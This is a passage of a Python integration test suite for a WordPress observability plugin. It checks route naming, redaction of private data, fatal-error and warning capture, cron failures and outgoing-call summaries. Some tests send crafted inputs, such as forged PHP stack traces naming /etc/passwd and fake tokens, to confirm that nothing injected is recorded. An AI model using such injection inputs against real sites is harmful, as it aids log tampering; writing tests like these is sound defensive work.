"""Tests of the plugin on a real WordPress. To be run by tests/run.sh."""
import base64
import concurrent.futures
import hashlib
import html
import io
import json
import pathlib
import re
import secrets
import subprocess
import sys
import tempfile
import time
import unittest
import urllib.parse
import zipfile

from bench import HERE, SLUG, TABLE, URL, Browser, add_rows, compose, count_rows, events, last_id, lock, php, shell, sql, test_password, timed, wp

PULL = f"/wp-json/{SLUG}/v1/events"
SETTINGS = f"/wp-admin/options-general.php?page={SLUG}"
UPLOADS = f"wp-content/uploads/{SLUG}"
DAY = 86400
BASE_FIELDS = {"schema_version", "@timestamp", "event_name", "method", "route", "status", "duration_ms", "db_queries", "memory_peak_mb", "fatal"}
MESSAGES = {"fatal_message", "warning_message", "mail_message"}
OTHER_FIELDS = {"fatal_type", "fatal_class", "fatal_file", "fatal_line", "threat", "ip_reputation", "attempts",
                "fatal_stack", "cron_hook", "cron_errors", "mail_failures",
                "http_calls", "http_calls_failed", "http_calls_ms", "http_call_host", "http_call_ms", "http_call_error",
                "warnings", "warning_type", "warning_file", "warning_line", *MESSAGES}
# Off by default, and read by WordPress with the others at the start of a page: no page pays a query for them.
OFF = {"centobs_error_messages": "0", "centobs_php_warnings": "0", "centobs_admin_logins": "0"}
OUR_OPTIONS = "SELECT option_name, option_value FROM wp_options WHERE option_name LIKE '%centobs%'"
visit = Browser()


def recorded(path, *a, browser=visit, **k):
    """Makes one request; returns (status, the event it recorded)."""
    before = last_id()
    code = browser(path, *a, **k)[0]
    found = events(before)
    assert len(found) == 1, f"{path}: {len(found)} event(s) instead of one: {found}"
    return code, found[0]


def multipart(field, value, file=""):
    """Body and headers of a form that may contain a file."""
    name = f'name="{field}"' + (f'; filename="{file}"' if file else "")
    return f"--B\r\nContent-Disposition: form-data; {name}\r\n\r\n{value}\r\n--B--\r\n".encode(), {"Content-Type": "multipart/form-data; boundary=B"}


def changes(after):
    """Site changes recorded since a row, as (change, component, outcome)."""
    found = [e for e in events(after) if e["event_name"] == "site_change"]
    for e in found:
        assert set(e) <= {"schema_version", "@timestamp", "event_name", "change", "component", "outcome"}, e
    return [(e["change"], e.get("component"), e.get("outcome")) for e in found]


def set_token():
    token = "centobs_" + secrets.token_urlsafe(32)
    wp("option", "update", "centobs_fingerprint", hashlib.sha256(token.encode()).hexdigest())
    return token


def pull(token, after=0, limit=5000, stream="", header="X-Centobs-Token", **more):
    q = urllib.parse.urlencode({"after": after, "limit": limit, "stream": stream, **more})
    return visit(f"{PULL}?{q}", headers={header: f"Bearer {token}" if header == "Authorization" else token})


def set_max_rows(value):
    wp("config", "set", "CENTOBS_MAX_ROWS", value, "--raw")
    time.sleep(3)  # PHP keeps the previous wp-config.php in memory for 2 seconds.


def loaded_options():
    return {name: value for name, value in json.loads(php("echo wp_json_encode( wp_load_alloptions() );")).items() if name in OFF}


def scheduled():
    return wp("cron", "event", "list", "--fields=hook,recurrence", "--format=csv")


class Routes(unittest.TestCase):
    def test_models(self):
        cases = [
            ("/", "front"), ("/hello-world/", "page:post"), ("/sample-page/", "page:page"),
            ("/confidential-slug-book/", "404"), ("/book/confidential-slug-book/", "page:book"),
            ("/book/", "archive"), ("/category/uncategorized/", "archive"),
            ("/?s=confidential-word", "search"), ("/feed/", "feed"), ("/confidential-address/", "404"),
            ("/robots.txt", "robots"), ("/wp-sitemap.xml", "sitemap"),
            ("/wp-login.php", "login"), ("/wp-admin/admin-ajax.php?action=test", "ajax"),
            ("/wp-cron.php", "cron"), ("/xmlrpc.php", "xmlrpc"),
            ("/wp-json/", "rest:/"), ("/wp-json/wp/v2/posts/1", "rest:/wp/v2/posts/{id}"),
            ("/?rest_route=/wp/v2/posts/1", "rest:/wp/v2/posts/{id}"),
            ("/wp-json/neighbour/v1/item/12/abc", "rest:/neighbour/v1/{...}"),
            ("/wp-json/neighbour/v1/closed/12", "rest:/neighbour/v1/{...}"),
            ("/wp-json/neighbour/v1/hook/9f8e7d6c5b4a39281706abcdef", "rest:/neighbour/v1/{...}"),
            ("/wp-json/neighbour/v1/internal", "rest:/neighbour/v1/{...}"),
            ("/wp-json/neighbour/v1", "rest:/neighbour/v1"), ("/wp-json/hook-9f8e7d6c5b/v1/jane-doe", "rest:/{redacted}/v1/{...}"),
            ("/wp-json/no/such/route", "rest:unknown"),
        ]
        for path, expected in cases:
            with self.subTest(path):
                self.assertEqual(recorded(path)[1]["route"], expected)

    def test_foreign_routes_in_the_core_namespace(self):
        for path, expected in (("clients/jane-doe", "/{...}"), ("zzsecret/jane", "/{...}"), ("books", "/books"), ("categories/1", "/categories/{id}"),
                               ("types", "/types"), ("", ""), ("users/1", "/users/{id}")):
            with self.subTest(path):
                self.assertEqual(recorded(f"/wp-json/wp/v2/{path}".rstrip("/"))[1]["route"], "rest:/wp/v2" + expected)

    def test_every_core_route_keeps_its_model(self):
        hidden = json.loads(php("""
            wp_set_current_user( 1 );
            $core = array_filter( array_keys( rest_get_server()->get_routes() ), fn( $r ) => preg_match( '#^/(wp|oembed|wp-[a-z-]+)/v?[0-9.]+/#', $r ) );
            echo wp_json_encode( array_values( array_filter( $core, fn( $r ) => str_contains( rest_route_model( $r ), '{...}' ) ) ) );"""))
        self.assertEqual([r for r in hidden if "jane" not in r], [])

    def test_trusted_namespace(self):
        item, hook = "/wp-json/neighbour/v1/item/12/abc", "/wp-json/neighbour/v1/hook/9f8e7d6c5b4a39281706abcdef"
        self.assertEqual(recorded(item, headers={"X-Test-Trust": "1"})[1]["route"], "rest:/neighbour/v1/item/{id}/{name}")
        self.assertEqual(recorded(hook, headers={"X-Test-Trust": "1"})[1]["route"], "rest:/neighbour/v1/hook/{redacted}")
        optional = "/wp-json/neighbour/v1/optional/9f8e7d6c5b4a39281706abcdef/3"
        self.assertEqual(recorded(optional, headers={"X-Test-Trust": "1"})[1]["route"], "rest:/neighbour/v1/optional/{redacted}")
        # A broken filter does not break the page and reveals nothing.
        code, e = recorded(item, headers={"X-Test-Broken-Filter": "1"})
        self.assertEqual((code, e["route"]), (200, "rest:/neighbour/v1/{...}"))

    def test_hidden_namespace_name(self):
        for name, expected in (("client-a", "/client-a/{...}"), ("", "/{redacted}/{...}"), ("jane@example.com", "/{redacted}/{...}")):
            self.assertEqual(recorded("/wp-json/neighbour/v1/item/12/abc", headers={"X-Test-Name": name})[1]["route"], "rest:" + expected)
        self.assertEqual(recorded("/wp-json/wp/v2/posts/1", headers={"X-Test-Name": "x"})[1]["route"], "rest:/wp/v2/posts/{id}")

    def test_admin(self):
        self.assertEqual(recorded("/wp-admin/options-general.php", browser=Browser().log_in("test-admin"))[1]["route"], "admin")

    def test_content_of_an_event(self):
        code, e = recorded("/hello-world/")
        self.assertEqual(set(e), BASE_FIELDS)
        self.assertRegex(e["@timestamp"], r"^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{3}Z$")
        self.assertEqual((e["schema_version"], e["event_name"], e["method"], e["status"], e["fatal"]), (1, "request", "GET", code, False))
        self.assertTrue(0 < e["duration_ms"] < 60000 and e["db_queries"] > 0 and e["memory_peak_mb"] > 0)

    def test_method_and_status(self):
        self.assertEqual(recorded("/hello-world/", method="HEAD")[1]["method"], "HEAD")
        code, e = recorded("/absent/")
        self.assertEqual((code, e["status"]), (404, 404))
        self.assertEqual(recorded("/", method="JANEDOE")[1]["method"], "OTHER")

    def test_wp_cli_is_not_recorded(self):
        before = last_id()
        wp("option", "get", "home")
        self.assertEqual(events(before), [])


class Privacy(unittest.TestCase):
    MARKS = ["jane.doe", "example.com", "very-secret-token", "203.0.113.77", "2001:db8::7", "spy-browser", "referrer.example",
             "secret-message", "secret-argument", "confidential", "cookie-value", "test_absent_function"]
    OPTIONS = tuple(OFF)

    def tearDown(self):
        for option in self.OPTIONS:
            wp("option", "update", option, "0")

    def test_no_sensitive_value_in_the_database(self):
        found = self.visit_with_sensitive_values()
        self.assertEqual({e["event_name"] for e in found}, {"request", "login_failed"})
        self.assertEqual(set().union(*found) & (MESSAGES | {"warnings"}), set())

    def test_no_sensitive_value_with_every_option(self):
        for option in self.OPTIONS:
            wp("option", "update", option, "1")
        # The errors of the neighbour plugin contain some of these words even when nobody sent them: here, the visitor does.
        found = self.visit_with_sensitive_values("&note=secret-message+test_absent_function")
        self.assertEqual({e["event_name"] for e in found}, {"request", "login_failed", "admin_login"})
        self.assertLessEqual(MESSAGES | {"warnings"}, set().union(*found))
        texts = [e[name] for e in found for name in MESSAGES if name in e]
        self.assertGreater(len(texts), 6)
        for text in texts:
            self.assertIn("{", text)

    def visit_with_sensitive_values(self, more=""):
        q = "?email=jane.doe@example.com&token=very-secret-token&ip=203.0.113.77" + more
        headers = {"X-Forwarded-For": "203.0.113.77", "Forwarded": "for=2001:db8::7", "User-Agent": "spy-browser",
                   "Referer": "https://referrer.example/?t=very-secret-token", "Cookie": "c=cookie-value",
                   "Authorization": "Bearer very-secret-token", "X-Centobs-Token": "very-secret-token"}
        before = last_id()
        for path in ["/", "/jane.doe@example.com/very-secret-token/", "/hello-world/", "/wp-json/wp/v2/posts/1",
                     "/wp-json/jane.doe/very-secret-token", "/wp-json/neighbour/v1/item/7/a-confidential",
                     "/wp-admin/admin-ajax.php", "/wp-login.php", PULL]:
            visit(path + q, headers=headers)
            visit(path + q, {"email": "jane.doe@example.com", "pwd": "very-secret-token",
                             "log": "jane.doe", "s": "confidential-word", "action": "very-secret-token"}, headers)
        visit("/?s=confidential-word+jane.doe@example.com", headers=headers)
        for error in ("test_exception", "test_missing_function", "test_late", "test_deep", "test_talkative", "test_previous", "test_client"):
            visit(f"/?{error}=very-secret-token{more}", headers=headers)
        for errors in ("missing", "user", "silenced", "notice,deprecated,user", "storm"):
            visit(f"/?test_errors={errors}{more}", headers=headers)
        visit(f"/?test_mail=1{more}", headers=headers)
        for call in ("refused", "closed", "dns", "tls", "blocked", "invalid", "address"):
            visit(f"/?test_call={call}{more}", headers=headers)
        visit("/?test_call=chosen&test_call_host=confidential.example.com", headers=headers)
        Browser().log_in("test-admin")
        found = events(before)
        self.assertGreaterEqual(len(found), 20)
        self.assertLessEqual(set().union(*found), BASE_FIELDS | OTHER_FIELDS)
        content = sql(f"SELECT data FROM {TABLE}") + sql(OUR_OPTIONS)
        for mark in [*self.MARKS, "test-admin"]:
            self.assertNotIn(mark, content)
        return found


class FatalErrors(unittest.TestCase):
    def test_exception_in_another_plugin(self):
        code, e = recorded("/?test_exception=1")
        self.assertEqual((code, e["status"], e["fatal"]), (500, 500, True))
        self.assertEqual((e["fatal_type"], e["fatal_class"], e["fatal_file"]), ("E_ERROR", "DomainException", "plugins/neighbour-plugin/neighbour-plugin.php"))
        self.assertIsInstance(e["fatal_line"], int)
        # From the call that failed to the first file.
        self.assertRegex(e["fatal_stack"][0], r"^wp-includes/class-wp-hook\.php\(\d+\)$")
        self.assertRegex(e["fatal_stack"][-1], r"^index\.php\(\d+\)$")

    def test_stack_without_arguments(self):
        before = last_id()
        self.assertIn("argument shown", visit("/?test_deep=1&test_reader=1")[2])  # PHP did write it in its message.
        e = events(before)[0]
        self.assertEqual(len(e["fatal_stack"]), 10)
        for frame in e["fatal_stack"]:
            self.assertRegex(frame, r"^plugins/neighbour-plugin/neighbour-plugin\.php\(\d+\)$")
        self.assertNotIn("secret", json.dumps(e))

    def test_stack_cannot_be_made_up(self):
        trace = "x\nStack trace:\n#0 /var/www/html/wp-content/plugins/jane-doe/jane.php(12): f()\n#1 /var/www/html/wp-login.php(7): g()\n#2 {main}"
        stack = recorded("/?test_message=" + urllib.parse.quote(trace))[1]["fatal_stack"]
        self.assertNotIn("wp-login.php(7)", stack)
        self.assertRegex(stack[-1], r"^index\.php\(")
        # Even when PHP writes nothing after the message, a file that does not exist is never recorded.
        e = recorded("/?test_talkative=" + urllib.parse.quote(trace))[1]
        self.assertNotIn("jane", json.dumps(e))
        # Without the place of the error just before it, the stack is not the one PHP writes, even if its files exist.
        for text in ("x\nStack trace:\n#0 /var/www/html/wp-login.php(7): g()", "x in /x.php:1\nStack trace:\n#0 /var/www/html/wp-login.php(7): g()"):
            self.assertNotIn("fatal_stack", recorded("/?test_talkative=" + urllib.parse.quote(text))[1])
        for place in ("", " in /x.php:11", " in /x.php:2", " in /y.php:1", " in /x.php:1 "):
            self.assertNotIn("fatal_stack", self.describe(1, f"Uncaught DomainException: x{place}\nStack trace:\n#0 /var/www/html/wp-login.php(7): g()"))
        # Nor is a text that does not come from an exception read as a stack.
        self.assertNotIn("fatal_stack", self.describe(1, trace))
        self.assertNotIn("fatal_stack", self.describe(256, "Uncaught " + trace))

    def describe(self, level, message, trace=None):
        error = {"type": level, "message": message, "file": "/x.php", "line": 1, **({} if trace is None else {"trace": trace})}
        return json.loads(php(f"echo wp_json_encode( describe_fatal_error( json_decode( <<<'E'\n{json.dumps(error)}\nE, true ) ) );"))

    def test_stack_reads_only_the_frames(self):
        root = "/var/www/html"
        shell("mkdir -p wp-content/plugins/neighbour-plugin/cache && touch wp-content/plugins/neighbour-plugin/cache/jane.php")
        lines = [
            f"{root}/wp-login.php(12): f('{root}/index.php(5): ')", "[internal function]: g()", "/etc/passwd(3): h()", f"{root}/wp-absent.php(4): i()",
            f"{root}/wp-content/plugins/neighbour-plugin/cache/jane.php(1): j()", f"{root}/wp-login.php(9) : eval()'d code(1): k()",
            f"{root}/wp-includes/../wp-login.php(8): l()", f"{root}/wp-login.php(123456789): m()", f"{root}/wp-cron.php(13): n()", "{main}"]
        text = "Uncaught DomainException: x in /x.php:1\nStack trace:\n" + "\n".join(f"#{n} {line}" for n, line in enumerate(lines)) + "\n  thrown"
        self.assertEqual(self.describe(1, text)["fatal_stack"], ["wp-login.php(12)", "wp-cron.php(13)"])
        self.assertNotIn("fatal_stack", self.describe(1, "Uncaught DomainException: x in /x.php:1\nStack trace:\n#0 {main}\n  thrown"))

    def test_stack_given_by_php_8_5(self):
        # Memory and time limits then have a stack too, with arguments in it.
        frame = {"file": "/var/www/html/wp-login.php", "line": 12, "function": "f", "args": ["secret-argument"]}
        trace = [frame, {"function": "g"}, "x", {"file": ["x"], "line": 1}, {**frame, "line": 13}, *[frame] * 20]
        e = self.describe(1, "Allowed memory size of 1 bytes exhausted", trace)
        self.assertEqual(e["fatal_stack"], ["wp-login.php(12)", "wp-login.php(13)"] + ["wp-login.php(12)"] * 8)
        self.assertNotIn("secret", json.dumps(e))

    def test_exception_that_shows_its_message(self):
        for message in ("jdoe@example.com not found", "SECRET_abcdef123: refused", "password123 invalid", "WP_Query: no", "test_function: x"):
            e = recorded("/?test_talkative=" + urllib.parse.quote(message))[1]
            self.assertTrue(e["fatal"])
            self.assertNotIn("fatal_class", e)

    def test_exception_with_a_previous_one(self):
        # PHP writes the previous exception first, but gives the file and line of the last one.
        e = recorded("/?test_previous=1")[1]
        self.assertEqual((e["fatal"], e["fatal_file"]), (True, "plugins/neighbour-plugin/neighbour-plugin.php"))
        self.assertNotIn("fatal_class", e)

    def test_name_of_a_generated_file(self):
        for folder in ("cache", "data/tmp", "uploads"):
            with self.subTest(folder):
                self.assertEqual(recorded(f"/?test_generated_file={folder}")[1]["fatal_file"], "other")

    def test_missing_function(self):
        self.assertEqual(recorded("/?test_missing_function=1")[1]["fatal_class"], "Error")

    def test_error_during_a_transaction(self):
        # Without care, MySQL would also cancel our row along with the unfinished work.
        self.assertEqual(recorded("/?test_transaction=1")[1]["fatal_class"], "LogicException")
        self.assertEqual(sql("SELECT COUNT(*) FROM wp_options WHERE option_name = 'test_unfinished'"), "0")

    def test_other_plugins_still_see_the_error(self):
        order = wp("option", "get", "active_plugins", "--format=json")
        self.assertLess(order.index(f"{SLUG}.php"), order.index("zz-error-reader.php"))
        name = "ab" * 16
        wp("option", "update", "centobs_ip_list_file", name)
        old = f"mkdir -p {UPLOADS} && touch -d @{int(time.time()) - 61} {UPLOADS}/pause"
        cases = {
            "no marker": ("true", ""),
            "temporary folder forbidden": ("true", "&test_basedir=1"),
            "paused": (f"mkdir -p {UPLOADS} && touch {UPLOADS}/pause", ""),
            "end of pause": (old, ""),
            "end of pause, protected folder": (f"{old} && chmod 555 {UPLOADS}", ""),
            "unreadable list": (f"mkdir -p {UPLOADS} && touch {UPLOADS}/reputation-{name}.bin && chmod 000 {UPLOADS}/reputation-{name}.bin", ""),
            "invalid address": ("true", ""),
        }
        reset = f"chmod -R u+rwX {UPLOADS} 2>/dev/null; rm -rf {UPLOADS}"
        wp("option", "update", "centobs_ip_list_enabled", "1")
        try:
            for case, (prepare, more) in cases.items():
                with self.subTest(case):
                    shell(f"{reset}; {prepare}")
                    headers = {"X-Test-Ip": "anything" if case == "invalid address" else "45.10.0.1"}
                    self.assertIn("last=1:Uncaught DomainException", visit("/?test_reader=1&test_exception=1" + more, headers=headers)[2])
                    # Without an error, none is made up.
                    self.assertIn("last=none", visit("/wp-json/no/such/route?test_reader=1" + more, headers=headers)[2])
        finally:
            shell(reset)
            wp("option", "update", "centobs_ip_list_enabled", "0")
            wp("option", "delete", "centobs_ip_list_file", check=False)

    def test_error_visible_when_a_file_of_the_stack_is_forbidden(self):
        # Looking for such a file causes a warning, which would replace the error.
        before = last_id()
        self.assertIn("last=1:Uncaught DomainException", visit("/?test_reader=1&test_exception=1&test_basedir=strict")[2])
        stack = events(before)[0]["fatal_stack"]
        self.assertTrue(any(frame.startswith("wp-includes/") for frame in stack))
        self.assertFalse(any(frame.startswith("index.php") for frame in stack))

    def test_error_visible_when_the_table_is_locked_or_missing(self):
        path = "/?test_reader=1&test_exception=1"
        try:
            with lock(f"{TABLE} READ"):
                self.assertIn("last=1:Uncaught DomainException", visit(path)[2])
        finally:
            shell(f"rm -f {UPLOADS}/pause")
        sql(f"RENAME TABLE {TABLE} TO set_aside")
        try:
            self.assertIn("last=1:Uncaught DomainException", visit(path)[2])
        finally:
            sql(f"RENAME TABLE set_aside TO {TABLE}")

    def test_memory_exhausted(self):
        e = recorded("/?test_memory=1")[1]
        self.assertTrue(e["fatal"])
        self.assertNotIn("fatal_class", e)

    def test_error_hidden_by_a_late_warning(self):
        e = recorded("/?test_late=1")[1]
        self.assertEqual((e["fatal"], e.get("fatal_class"), e["route"]), (True, "RuntimeException", "front"))


class Background(unittest.TestCase):
    """Scheduled tasks and e-mails: what fails without anybody seeing it."""

    def setUp(self):
        self.saved = sql("SELECT HEX(option_value) FROM wp_options WHERE option_name = 'cron'")

    def tearDown(self):
        sql(f"UPDATE wp_options SET option_value = UNHEX('{self.saved}') WHERE option_name = 'cron'")
        sql("DELETE FROM wp_options WHERE option_name LIKE '%doing_cron'")

    def set_tasks(self, *hooks, schedule="b:0;"):
        """Makes these tasks the only ones. In SQL: wp-cli would start WP-Cron itself, and take its lock."""
        event = f'a:1:{{s:32:"{hashlib.md5(b"a:0:{}").hexdigest()}";a:3:{{s:8:"schedule";{schedule}s:8:"interval";i:3600;s:4:"args";a:0:{{}}}}}}'
        tasks = "".join(f's:{len(h)}:"{h}";{event}' for h in hooks)
        cron = f'a:2:{{i:{int(time.time()) - 1};a:{len(hooks)}:{{{tasks}}}s:7:"version";i:2;}}'
        sql(f"DELETE FROM wp_options WHERE option_name LIKE '%doing_cron'; UPDATE wp_options SET option_value = '{cron}' WHERE option_name = 'cron'")

    def run_tasks(self, *hooks, schedule="b:0;", query=""):
        self.set_tasks(*hooks, schedule=schedule)
        return recorded("/wp-cron.php" + query)[1]

    def test_task_that_ends_in_a_fatal_error(self):
        for hook in ("test_task_exception", "test_task_memory"):
            with self.subTest(hook):
                e = self.run_tasks(hook)
                self.assertEqual((e["route"], e["fatal"], e["cron_hook"]), ("cron", True, hook))
                self.assertNotIn("cron_errors", e)

    def test_no_name_without_a_failed_task(self):
        # After a plain exit, WordPress still believes that the task is running.
        for hook in ("test_task_exit", "test_task_harmless"):
            e = self.run_tasks(hook)
            self.assertFalse(e["fatal"])
            self.assertNotIn("cron_hook", e)
        # An error before any task, or on an ordinary page: the first hook is one of WordPress's own.
        e = self.run_tasks("test_task_harmless", query="?test_exception=1")
        self.assertEqual((e["route"], e["fatal"]), ("cron", True))
        self.assertNotIn("cron_hook", e)
        self.assertNotIn("cron_hook", recorded("/?test_exception=1")[1])
        for hook in ("init", "wp_loaded"):
            e = self.run_tasks("test_task_harmless", query=f"?test_global_hook={hook}")
            self.assertEqual((e["route"], e["fatal"]), ("cron", True))
            self.assertNotIn("cron_hook", e)

    def test_task_that_cannot_be_rescheduled(self):
        e = self.run_tasks("test_task_a", "test_task_b", schedule='s:6:"hourly";', query="?test_no_reschedule=1")
        self.assertEqual((e["fatal"], e["cron_hook"], e["cron_errors"]), (False, "test_task_a", 2))
        # One task that fails both ways counts once.
        e = self.run_tasks("test_task_a", schedule='s:6:"hourly";', query="?test_no_reschedule=1&test_no_unschedule=1")
        self.assertEqual((e["cron_hook"], e["cron_errors"]), ("test_task_a", 1))
        e = self.run_tasks("test_task_a", query="?test_no_unschedule=1")
        self.assertEqual((e["cron_hook"], e["cron_errors"]), ("test_task_a", 1))
        # The task that stopped everything matters more.
        e = self.run_tasks("test_task_a", "test_task_exception", query="?test_no_unschedule=1")
        self.assertEqual((e["cron_hook"], e["cron_errors"]), ("test_task_exception", 2))

    def test_name_of_a_task(self):
        cases = {
            "wp_version_check": "wp_version_check", "action_scheduler/run.queue-v2": "action_scheduler/run.queue-v2", "mail-2.0.1": "mail-2.0.1",
            "send_reminder_123456": "send_reminder_{redacted}", "sync_9f8e7d6c5b_now": "sync_{redacted}_now", "call_06-12-34-56-78": "call_{redacted}",
            "job_550e8400-e29b-41d4-a716-446655440000": "job_{redacted}", "job_aGhKjLmNbVcXz1Qw": "job_{redacted}", "job_" + "a" * 41: "job_{redacted}",
            "call_06_a_12_b": "call_{redacted}_a_{redacted}_b", "v2_sync_3x_now_41": "{redacted}_sync_{redacted}_now_{redacted}",
            "jane.doe@example.com": "other", "send mail": "other", "envoyé": "other", "": "other", "a\n": "other", "a" * 40 + "_" + "b" * 40: "other",
            "_".join(["1234", "a"] * 11): "other",  # Longer than 80 characters once redacted.
        }
        names = json.dumps(list(cases))
        found = json.loads(php(f"echo wp_json_encode( array_map( fn( $n ) => task_name( $n ), json_decode( <<<'E'\n{names}\nE ) ) );"))
        self.assertEqual(dict(zip(cases, found)), cases)

    def test_emails_not_sent(self):
        e = recorded("/?test_mail=2")[1]
        self.assertEqual((e["mail_failures"], e["fatal"]), (2, False))
        for text in ("jane", "example.com", "secret"):
            self.assertNotIn(text, json.dumps(e))


class Warnings(unittest.TestCase):
    """PHP warnings. The handler surrounds the whole site: with it or without it, a page must see the same thing."""
    OURS = "CentralObservabilityConnector\\handle_php_error"
    HANDLER = """<?php
// Loaded before every plugin, as an error logger can be.
function test_previous( ...$error ) {
	$GLOBALS['test_handled'][] = array( ...$error, error_reporting() );
	if ( 'throw' === $_GET['test_previous_handler'] ) {
		throw new ErrorException( $error[1], 0, $error[0], ...array_slice( $error, 2 ) );
	}
	return array( 'true' => true, 'null' => null )[ $_GET['test_previous_handler'] ] ?? false;
}
class Test_Private_Handler {
	public function __construct() {
		set_error_handler( array( $this, 'handle' ) );
	}
	private function handle() {
		return true;
	}
}
if ( isset( $_GET['test_previous_handler'] ) ) {
	switch ( $_GET['test_previous_handler'] ) {
		case 'private':
			new Test_Private_Handler();
			break;
		case 'some': // PHP tells nobody that this one is only for warnings.
			set_error_handler( 'test_previous', E_WARNING );
			break;
		case 'removed': // Puts back what was there before, once every plugin is loaded.
			set_error_handler( 'test_previous' );
			add_action( 'plugins_loaded', 'restore_error_handler', 10, 0 );
			break;
		default:
			set_error_handler( 'test_previous' );
	}
}
"""

    @classmethod
    def setUpClass(cls):
        shell("mkdir -p wp-content/mu-plugins && cat > wp-content/mu-plugins/test-handler.php", stdin=cls.HANDLER)

    @classmethod
    def tearDownClass(cls):
        shell("rm -r wp-content/mu-plugins")

    def setUp(self):
        wp("option", "update", "centobs_php_warnings", "1")

    def tearDown(self):
        wp("option", "update", "centobs_php_warnings", "0")

    def report(self, kinds, previous=None):
        """What the page saw, then the event."""
        before = last_id()
        more = "" if previous is None else f"&test_previous_handler={previous}"
        body = visit(f"/?test_errors={kinds}{more}")[2]
        found = events(before)
        self.assertEqual(len(found), 1, body)
        self.assertIn("report=", body)
        report, handler = body[body.index("report="):].split(" handler=")
        return report, handler, found[0]

    def test_off_by_default(self):
        wp("option", "update", "centobs_php_warnings", "0")
        _, handler, e = self.report("missing,user")
        self.assertEqual((handler, set(e)), ("NULL", BASE_FIELDS))

    def test_fields(self):
        _, handler, e = self.report("notice,deprecated,silenced,missing,user,missing")
        self.assertEqual(handler, self.OURS)
        line = next(n for n, text in enumerate((HERE / "neighbour-plugin/neighbour-plugin.php").read_text().splitlines(), 1) if "$none['jane-doe'];" in text)
        self.assertEqual({name: value for name, value in e.items() if name.startswith("warning")},
                         {"warnings": 3, "warning_type": "E_WARNING", "warning_file": "plugins/neighbour-plugin/neighbour-plugin.php", "warning_line": line})
        self.assertFalse(e["fatal"])
        self.assertEqual(self.report("user,missing")[2]["warning_type"], "E_USER_WARNING")
        for kinds in ("silenced", "notice,deprecated"):
            self.assertEqual(set(self.report(kinds)[2]), BASE_FIELDS)

    def test_storm(self):
        e = self.report("storm")[2]
        self.assertEqual(e["warnings"], 10000)
        self.assertNotIn("secret", json.dumps(e))

    def test_the_page_sees_no_difference(self):
        kinds = "missing,user,silenced,notice,deprecated,temporary,above,user"
        for previous in (None, "false", "true", "null", "throw", "some", "removed", "private"):
            with self.subTest(previous):
                wp("option", "update", "centobs_php_warnings", "1")
                seen, _, e = self.report(kinds, previous)
                handler = self.report("user", previous)[1]
                wp("option", "update", "centobs_php_warnings", "0")
                self.assertEqual(seen, self.report(kinds, previous)[0])
                # Another handler was there first: ours is not installed at all.
                self.assertEqual(e.get("warnings"), 3 if previous is None else None)
                self.assertTrue(previous in (None, "removed", "private") or "Stock of" in seen, seen)
                self.assertEqual(handler, {None: self.OURS, "removed": "NULL", "private": "array"}.get(previous, "test_previous"))

    def test_error_still_visible_to_other_plugins(self):
        FatalErrors("test_other_plugins_still_see_the_error").debug()

    def test_with_a_fatal_error(self):
        e = recorded("/?test_exception=1&test_previous_handler=false")[1]
        self.assertEqual((e["fatal"], e["fatal_class"]), (True, "DomainException"))
        self.assertNotIn("warnings", e)

    def test_odd_calls(self):
        # Another handler can call ours with anything. A long text is not kept in memory, and nothing is ever thrown.
        out = php("""
            $long = array( 2, str_repeat( 'x', 70000 ), '/x.php', -5, array() );
            foreach ( array( array(), array( 2 ), array( '2', 'x' ), array( 2, array(), null, 'x' ), $long ) as $error ) {
                Request_State::$first_warning = null;
                echo wp_json_encode( array( handle_php_error( ...$error ), Request_State::$first_warning, warnings()['warning_line'] ?? null ) ), "\n";
            }""")
        for line in out.splitlines():
            self.assertLess(len(line), 200)
            self.assertIs(json.loads(line)[0], False)

    def test_not_with_wp_cli(self):
        self.assertEqual(php("$h = set_error_handler( null ); echo is_string( $h ) ? $h : gettype( $h );"), "NULL")


class OutgoingCalls(unittest.TestCase):
    FIELDS = ("http_calls", "http_calls_failed", "http_call_host", "http_call_error")

    def call(self, kinds, more="", *a, **k):
        e = recorded(f"/?test_call={kinds}{more}", *a, **k)[1]
        self.assertFalse(e["fatal"])
        for text in ("jane", "secret", "token", "server.php"):
            self.assertNotIn(text, json.dumps(e))
        return e

    def summary(self, *a, **k):
        e = self.call(*a, **k)
        return tuple(e.get(name) for name in self.FIELDS)

    def test_good_calls(self):
        e = self.call("good,good")
        self.assertEqual((e["http_calls"], e["http_calls_failed"]), (2, 0))
        self.assertTrue(0 < e["http_calls_ms"] < 1000)
        self.assertEqual([name for name in e if name.startswith("http_call_")], [])  # Neither failed nor slow: no host.

    def test_kinds_of_failure(self):
        cases = {"refused": ("web", "503"), "closed": ("db", "connect"), "dns": ("nowhere.invalid", "dns"), "tls": ("web", "tls"),
                 "blocked": ("blocked.example", "blocked"), "invalid": (None, "other"), "timeout": ("web", "timeout"), "address": ("ip", "connect")}
        for kind, (host, error) in cases.items():
            with self.subTest(kind):
                self.assertEqual(self.summary(kind), (1, 1, host, error))

    def test_slow_call(self):
        e = self.call("slow,good")
        self.assertEqual(tuple(e.get(name) for name in self.FIELDS), (2, 0, "web", None))
        self.assertTrue(1100 <= e["http_call_ms"] <= e["http_calls_ms"] < 5000)

    def test_worst_call(self):
        # A failure matters more than a slow answer, whatever the order.
        for kinds in ("slow,closed,good", "closed,slow"):
            e = self.call(kinds)
            self.assertEqual((e["http_calls_failed"], e["http_call_host"], e["http_call_error"]), (1, "db", "connect"))
            self.assertLess(e["http_call_ms"], 1000)
            self.assertGreater(e["http_calls_ms"], 1100)
        # Then the slowest of the failures.
        self.assertEqual(self.summary("closed,timeout,refused"), (3, 3, "web", "timeout"))

    def test_calls_not_counted(self):
        # WordPress starts WP-Cron without waiting, and another plugin can answer instead of the network.
        for kinds in ("nonblocking", "answered", "nonblocking,answered"):
            self.assertEqual(set(self.call(kinds)), BASE_FIELDS)
        self.assertEqual(self.summary("answered,good,nonblocking"), (1, 0, None, None))

    def test_host_sent_by_the_visitor(self):
        name = "jane-doe.invalid"
        hidden = (1, 1, "{request}", "dns")
        self.assertEqual(self.summary("chosen", "&test_call_host=" + name), hidden)
        self.assertEqual(self.summary("chosen", "&test_call_host=" + name.upper()), hidden)
        self.assertEqual(self.summary("chosen", "&test_call_host=" + "".join(f"%{ord(c):02x}" for c in name)), hidden)
        self.assertEqual(self.summary("chosen", data={"test_call_host": name}), hidden)
        body = json.dumps({"host": name}).replace("j", "\\u006a").encode()
        self.assertEqual(self.summary("json", data=body, headers={"Content-Type": "application/json"}), hidden)
        for headers in ({"Cookie": "a=nowhere.invalid"}, {"Referer": "https://nowhere.invalid/x"}, {"X-Any": "nowhere.invalid"}):
